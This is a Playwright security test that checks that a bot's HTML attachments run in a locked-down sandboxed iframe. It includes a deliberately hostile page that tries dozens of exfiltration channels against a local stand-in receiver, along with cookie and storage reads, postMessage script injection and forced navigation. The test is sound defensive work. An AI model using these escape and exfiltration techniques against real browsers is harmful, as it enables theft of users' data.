// A Bot's HTML page with scripts (ADR 0041) against a REAL botd in an isolated HOME/DATA (never production), with a fake harness. It runs only when asked, and no way out
// reaches another site: HTTP and STUN receivers must hear nothing, and no name may be looked up. BOTD = path of the botd binary; needs web/dist; PW = path of playwright; SHOTS = screenshot folder (optional).
import { spawn } from "node:child_process"; import fs from "node:fs"; import os from "node:os"; import path from "node:path"; import net from "node:net"; import dgram from "node:dgram"; import { DatabaseSync } from "node:sqlite";
const pw = await import(process.env.PW ?? "playwright"), { chromium } = pw.default ?? pw;
const root = fs.mkdtempSync(path.join(os.tmpdir(), "html-")), PASS = "pw-real-test", { SHOTS: shots } = process.env; if (shots) fs.mkdirSync(shots, { recursive: true });
let fails = 0; const ok = (c, m, x = "") => { if (!c) fails++; console.log(c ? "ok  " : "FAIL", m, c ? "" : JSON.stringify(x)?.slice(0, 600)); };
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const until = async (what, f) => { for (let i = 0; i < 200; i++) { const v = await f().catch(() => null); if (v) return v; await wait(50); } throw new Error("timed out: " + what); };
fs.mkdirSync(`${root}/bin`); fs.writeFileSync(`${root}/bin/claude`, `#!/bin/bash\ncase "$*" in *"-p /usage"*) echo '{}'; exit;; esac\necho '{"type":"result","is_error":false}'\n`, { mode: 0o755 });

// The other site: it notes every connection and what was asked, over HTTP and STUN.
const heard = [], site = net.createServer((s) => { heard.push("connection"); s.on("error", () => {}); s.once("data", (d) => { heard.push(String(d).split("\r\n")[0]); s.end("HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 1\r\nConnection: close\r\n\r\nx"); }); });
await new Promise((r) => site.listen(0, "127.0.0.1", r)); const S = `127.0.0.1:${site.address().port}`, H = `http://${S}`;
const stun = dgram.createSocket("udp4"); stun.on("message", () => heard.push("stun")); await new Promise((r) => stun.bind(0, "127.0.0.1", r)); const U = `stun:127.0.0.1:${stun.address().port}`;
// What runs in the page: each way out, by itself. The names end in .leak.test: the net-log must have none.
const ways = `const H="${H}",go=(f)=>{try{const r=f();r?.catch?.(()=>{})}catch{}},add=(t,a,to=document.body)=>{const e=document.createElement(t);for(const k in a)e.setAttribute(k,a[k]);to.append(e);return e};
go(()=>fetch(H+"/fetch",{mode:"no-cors"}));go(()=>{const x=new XMLHttpRequest;x.open("GET",H+"/xhr");x.send()});go(()=>navigator.sendBeacon(H+"/beacon","x"));go(()=>new WebSocket("ws://${S}/ws"));go(()=>new EventSource(H+"/es"));go(()=>new WebTransport("https://${S}/wt").ready);
go(()=>new Image().src=H+"/img");go(()=>add("link",{rel:"stylesheet",href:H+"/css"}));go(()=>add("style",{}).textContent='@import "'+H+'/import";@font-face{font-family:q;src:url('+H+'/font)}body{font-family:q;background:url('+H+'/bg)}');
go(()=>add("script",{src:H+"/script"}));go(()=>import(H+"/module"));go(()=>new Worker(H+"/worker"));go(()=>new Worker(URL.createObjectURL(new Blob(["fetch('"+H+"/blobworker',{mode:'no-cors'})"]))));
for(const t of ["iframe","embed"])go(()=>add(t,{src:H+"/"+t}));go(()=>add("object",{data:H+"/object"}));go(()=>add("video",{src:H+"/video"}));go(()=>{const f=add("form",{action:H+"/form",method:"post"});f.submit()});
go(()=>open(H+"/popup"));go(()=>add("a",{href:H+"/blank",target:"_blank",ping:H+"/ping"}).click());
for(const r of ["prerender","prefetch","preload","modulepreload","preconnect","dns-prefetch","icon","manifest"]){go(()=>add("link",{rel:r,as:"script",href:H+"/"+r},document.head));go(()=>add("link",{rel:r,as:"script",href:"http://"+r+".leak.test/"},document.head))}
go(()=>add("script",{type:"speculationrules"}).textContent=JSON.stringify({prerender:[{urls:[H+"/rules"]}],prefetch:[{urls:[H+"/rules2"]}]}));
go(()=>{const p=new RTCPeerConnection({iceServers:[{urls:"${U}"},{urls:"stun:rtc.leak.test:3478"}]});p.createDataChannel("x");return p.createOffer().then((o)=>p.setLocalDescription(o))});`;
const evil = `<!doctype html><title>Report</title><h1>Report</h1><p id=t>still</p><a id=out href="${H}/click?secret=1">out</a>
<script>document.getElementById("t").textContent="ran";window.saw={};for(const [k,f] of Object.entries({parent:()=>parent.document.title,top:()=>top.document.title,cookie:()=>document.cookie,storage:()=>localStorage.length,db:()=>indexedDB.open("x")&&caches.keys})){try{f();saw[k]="open"}catch(e){saw[k]=e.name}}
for(const p of ["/api/state","/api/bots"])fetch(new URL(p,"__APP__")).then((r)=>saw[p]=r.status,(e)=>saw[p]=e.name);
${ways}
for(const w of [parent,top])for(const m of ["<h1>REPLACED</h1><script>parent.pwned=1<\\/script>",{type:"open",chat:"x"},{type:"skip-waiting"}])w.postMessage(m,"*");
try{top.location="${H}/top"}catch{};try{parent.location="${H}/parent"}catch{}</script>
<iframe srcdoc='<script>${ways.replaceAll("&", "&amp;").replaceAll("'", "&#39;")}</script>'></iframe></html>`;
// Each of these takes the page itself away, or tries to take the app back.
const leaving = { "download.html": `<h1>Leaving</h1><script>setTimeout(()=>{const a=document.createElement("a");a.href="${H}/download?secret=1";a.download="x";a.click()},300)</script>`, "back.html": `<h1>Leaving</h1><script>setTimeout(()=>{for(let i=0;i<3;i++)history.back();history.go(-2)},300)</script>`, "location.html": `<h1>Leaving</h1><script>setTimeout(()=>{location.href="${H}/location?secret=1"},300)</script>`, "refresh.html": `<h1>Leaving</h1><script>const m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url=${H}/refresh";document.head.append(m)</script>` };
const table = `<!doctype html><style>body{font:16px system-ui;padding:16px}</style><h1>Sales</h1><label>Filter <input oninput="for(const l of document.querySelectorAll('li'))l.hidden=!l.textContent.includes(this.value)"></label><ul><li>north</li><li>south</li></ul><p id=n>no scripts</p><script>document.getElementById("n").textContent="scripts on"</script><p>"A" &amp;amp; B</p>`;
const files = { "table.html": table, "evil.html": evil, ...leaving, "loop.html": `<h1>Loop</h1><script>setTimeout(()=>{for(;;);},300)</script>` };

const port = await new Promise((r) => { const s = net.createServer().listen(0, "127.0.0.1", () => { const p = s.address().port; s.close(() => r(p)); }); });
const botd = spawn(process.env.BOTD, [], { cwd: root, env: { PATH: `${root}/bin:/usr/bin:/bin`, HOME: root, DATA_DIR: `${root}/data`, WORKSPACE_DIR: `${root}/ws`, LOAD_PROC_DIR: root, PORT: `${port}`, AUTH_PASSWORD: PASS, SCREENS: "off", BACKUP_HOURS: "0", WEB_DIR: new URL("../dist", import.meta.url).pathname }, stdio: "ignore" });
process.on("exit", () => { botd.kill(); fs.rmSync(root, { recursive: true, force: true }); });
const url = `http://127.0.0.1:${port}`, auth = { authorization: "Basic " + Buffer.from(`user:${PASS}`).toString("base64"), "content-type": "application/json" };
await until("botd", async () => (await fetch(`${url}/healthz`)).ok);
await fetch(`${url}/api/bots`, { method: "POST", headers: auth, body: JSON.stringify({ name: "Ada", color: "#4aa3ff", shape: "round", harness: "claude" }) });
const bot = (await (await fetch(`${url}/api/bots`, { headers: auth })).json()).find((b) => b.name === "Ada").id;
{ const lines = Object.entries(files).map(([name, text], i) => { const d = `${root}/data/bots/${bot}/attachments/${String(i).padStart(32, "0")}`; fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(`${d}/${name}`, text.replace("__APP__", url)); return `File path: ${d}/${name}`; });
  const db = new DatabaseSync(`${root}/data/app.sqlite`); db.exec("PRAGMA busy_timeout = 5000"); db.prepare("INSERT INTO messages (id, bot_id, role, text, status, created_at, thread_id) VALUES (1000, ?, 'bot', ?, 'done', ?, 1000)").run(bot, `Here\n${lines.join("\n")}`, Date.now()); db.close(); }

const log = `${root}/net.json`, br = await chromium.launch({ channel: "chromium", args: [`--log-net-log=${log}`] }); // the whole browser: the headless shell never prerenders or connects ahead
const enter = async (o = {}, init) => {
  const c = await br.newContext({ viewport: { width: 1280, height: 800 }, ...o }), p = await c.newPage(); p.setDefaultTimeout(10000); if (init) await p.addInitScript(init);
  await p.goto(url); await p.locator("#login-password").fill(PASS); await p.locator("button.go").click(); await p.locator(".bot-row:visible").getByText("Ada", { exact: true }).click(); await p.locator("button.chip", { hasText: "table.html" }).waitFor(); return p;
};
const dlg = (p) => p.locator("dialog.att-big"), run = (p) => p.getByRole("button", { name: "Run scripts" }), open = async (p, name) => { await p.locator("button.chip", { hasText: name }).click(); await dlg(p).locator("iframe").waitFor(); };
const inside = (at) => at.frameLocator("iframe").frameLocator("iframe"), close = async (p) => { await dlg(p).getByRole("button", { name: "Close" }).click(); await dlg(p).waitFor({ state: "detached" }); };
const shot = (p, name) => shots && wait(400).then(() => p.screenshot({ path: `${shots}/${name}.png` }));

async function works(W, height, scheme) {
  const w = `${W} ${scheme}`, p = await enter({ viewport: { width: W, height }, colorScheme: scheme, ...(W < 700 && { isMobile: true, hasTouch: true }) }), doc = inside(dlg(p));
  await until("the service worker", () => p.evaluate(() => navigator.serviceWorker.ready.then(() => true))); await p.reload(); await p.locator("button.chip", { hasText: "table.html" }).or(p.locator(".bot-row:visible").getByText("Ada", { exact: true })).first().click(); if (!(await dlg(p).count())) await p.locator("button.chip", { hasText: "table.html" }).click();
  ok(await until("the worker's page", () => p.evaluate(() => !!navigator.serviceWorker.controller)), `${w}: with the service worker in charge`);
  await doc.getByText("no scripts").waitFor(); ok(await dlg(p).locator("iframe").getAttribute("sandbox") === "", `${w}: it opens still`); await shot(p, `still-${W}-${scheme}`);
  await run(p).click(); await doc.getByText("scripts on").waitFor(); const focused = await p.getByRole("button", { name: "Stop" }).evaluate((e) => e === document.activeElement); await doc.getByRole("textbox").fill("nor");
  ok(await doc.getByText("north").isVisible() && !(await doc.getByText("south").isVisible()) && await doc.getByText('"A" &amp; B', { exact: true }).isVisible(), `${w}: after Run scripts its filter works`);
  const attrs = await dlg(p).locator("iframe").evaluate((f) => [...f.attributes].map((a) => a.name + "=" + a.value).join()); ok(/sandbox=allow-scripts(,|$)/.test(attrs) && !/allow=/.test(attrs), `${w}: with scripts and nothing else allowed`, attrs);
  const fit = () => dlg(p).evaluate((d) => ({ side: d.scrollWidth - d.clientWidth, btn: [...d.querySelectorAll("button")].map((b) => b.getBoundingClientRect().height), frame: d.querySelector("iframe").getBoundingClientRect().height, bottom: d.getBoundingClientRect().bottom - innerHeight })), fits = (b) => b.side <= 0 && b.bottom <= 0 && b.frame > height * 0.4 && b.btn.every((h) => h >= (W < 700 ? 44 : 32)); await until("the dialog at rest", async () => fits(await fit())).catch(() => {}); ok(fits(await fit()), `${w}: it fits`, await fit());
  await shot(p, `running-${W}-${scheme}`);
  ok(focused, `${w}: the focus stays on the button`);
  await p.getByRole("button", { name: "Stop" }).click(); await doc.getByText("no scripts").waitFor(); ok(true, `${w}: Stop: still again`);
  await run(p).click(); await doc.getByText("scripts on").waitFor(); await close(p); await until("no frame left", async () => p.frames().length === 1); ok(true, `${w}: closed, no frame is left`);
  await open(p, "table.html"); await doc.getByText("no scripts").waitFor(); ok(true, `${w}: opened again it is still`);
  // Workspace
  await dlg(p).getByRole("button", { name: "Workspace" }).click(); await dlg(p).waitFor({ state: "detached" }); const ws = inside(p); await ws.getByText("no scripts").waitFor(); await run(p).click(); await ws.getByText("scripts on").waitFor(); await shot(p, `workspace-${W}-${scheme}`);
  await p.getByRole("button", { name: "Edit copy" }).click(); await p.getByLabel("Artifact source").fill(table + "edited"); await ws.getByText("no scripts").waitFor(); ok(true, `${w}: in Workspace too, and an edit stops it`);
  await p.context().close();
}
async function noWayOut() {
  const p = await enter(), popups = []; p.context().on("page", (x) => popups.push(x.url())); p.on("download", () => popups.push("download"));
  await open(p, "evil.html"); await wait(700); ok(await inside(dlg(p)).locator("#t").textContent() === "still", "evil: nothing runs until asked");
  const at = p.url(); await run(p).click(); const doc = inside(dlg(p)); await doc.getByText("ran", { exact: true }).waitFor(); await wait(2500);
  const saw = await doc.locator("#t").evaluate(() => window.saw); ok(["parent", "top", "cookie", "storage", "db"].every((k) => saw[k] === "SecurityError") && saw["/api/state"] === "TypeError" && saw["/api/bots"] === "TypeError", "evil: it reads nothing of the app: page, cookies, storage, API", saw);
  ok(await doc.getByRole("heading", { name: "Report" }).isVisible() && !(await p.evaluate(() => window.pwned)) && p.url() === at && await dlg(p).isVisible(), "evil: its messages change neither the page nor the app, which stays where it is");
  ok(!popups.length, "evil: no window, no download", popups); await doc.locator("#out").click({ button: "middle" }); await doc.locator("#out").click({ modifiers: ["ControlOrMeta"] }); await wait(500); await doc.locator("#out").click(); await wait(500); await close(p); popups.length = 0; // new tabs, but empty: `heard`, below, tells
  for (const name of Object.keys(leaving)) { await open(p, name); await run(p).click(); await inside(dlg(p)).getByRole("heading", { name: "Leaving" }).waitFor().catch(() => {}); await wait(1000); ok(p.url() === at && !popups.length && await dlg(p).isVisible(), `${name}: the app stays`, [p.url(), popups]); await close(p); }
  await p.context().close();
}
async function loops() {
  const p = await enter(); await open(p, "loop.html"); await run(p).click(); await wait(1200);
  const t = Date.now(); await p.getByRole("button", { name: "Stop" }).click(); await dlg(p).locator('iframe[title^="Static"]').waitFor(); ok(Date.now() - t < 2000, "loop: the app goes on, and Stop stops it", Date.now() - t); await p.context().close();
}
// The browser doesn't say that it blocks: the header is gone, or it only reports.
async function closed() {
  for (const [what, change] of [["no header", (h) => { delete h["connection-allowlist"]; }], ["a report-only header", (h) => { h["connection-allowlist-report-only"] = h["connection-allowlist"]; delete h["connection-allowlist"]; }]]) {
    const p = await enter({ serviceWorkers: "block" }); let changed = 0; await p.route("**/frame.html", async (r) => { const res = await r.fetch(), headers = res.headers(); change(headers); changed++; await r.fulfill({ response: res, headers }); });
    await open(p, "table.html"); await run(p).click(); await dlg(p).frameLocator("iframe").getByText("Scripts stay off").waitFor();
    ok(changed && !p.frames().some((f) => f.url() === "about:srcdoc") && !(await inside(dlg(p)).getByText("scripts on").count()), `${what}: the scripts stay off, and it says so`); if (what === "no header") await shot(p, "off"); await p.context().close();
  }
  const p = await enter({}, () => Object.defineProperty(navigator, "userAgentData", { value: undefined })); await open(p, "table.html"); await inside(dlg(p)).getByText("no scripts").waitFor(); ok(!(await run(p).count()), "a browser that doesn't say it is Chromium: no button"); await p.context().close();
}
await Promise.all([works(1280, 800, "dark"), works(390, 844, "light"), noWayOut(), loops(), closed()]);
ok(!heard.length, "no way out: nothing reached the other site", [...new Set(heard)]);
await br.close();
const names = [...new Set(fs.readFileSync(log, "utf8").match(/[a-z-]+\.leak\.test/g))]; ok(!names.length, "no name was looked up", names);
// The receivers do hear: the same page with nothing around it.
{ const b = await chromium.launch({ channel: "chromium" }), p = await b.newPage(); await p.goto(`${url}/lab`); await p.setContent(evil).catch(() => {}); await until("the other site", async () => heard.includes("stun") && heard.some((h) => h.includes("/fetch")) && heard.some((h) => h.includes("/prerender"))).catch(() => {}); ok(heard.includes("stun") && heard.some((h) => h.includes("/prerender")), "without the frames it does get out", [...new Set(heard)]); await b.close(); }
console.log(fails ? `${fails} failed` : "all ok"); process.exit(fails ? 1 : 0);
